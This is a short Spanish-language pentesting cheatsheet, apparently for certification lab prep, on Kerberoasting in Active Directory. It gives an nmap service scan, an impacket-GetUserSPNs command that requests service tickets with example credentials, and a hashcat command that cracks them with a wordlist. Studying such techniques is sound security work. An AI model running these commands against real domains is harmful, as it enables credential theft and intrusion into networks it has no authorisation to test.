---
title: "Kerberoasting y Enumeración Active Directory"
date: 2026-12-21
updated: 2026-12-24
topic: "active-directory"
doc_type: "cheatsheet"
status: "active"
reviewed: true
provenance: "own"
trust: "trusted"
techniques: ["T1558.003 (Kerberoasting)"]
tags: [cpts, kerberos, nmap]
---

# Kerberoasting y Enumeración Active Directory

## Escaneo de Servicios

Detección de versiones y scripts por defecto con Nmap:

```bash
nmap -sV -sC -p 88,389,445,3268 10.129.10.5
```

## Extracción de Tickets TGS (T1558.003)

Con `impacket-GetUserSPNs` solicitamos tickets TGS cifrados con RC4/AES para cuentas de servicio con SPN registrado:

```bash
impacket-GetUserSPNs.py -request -dc-ip 10.129.10.5 corp.local/user:pass -outputfile hashes.kerberoast
hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt
```
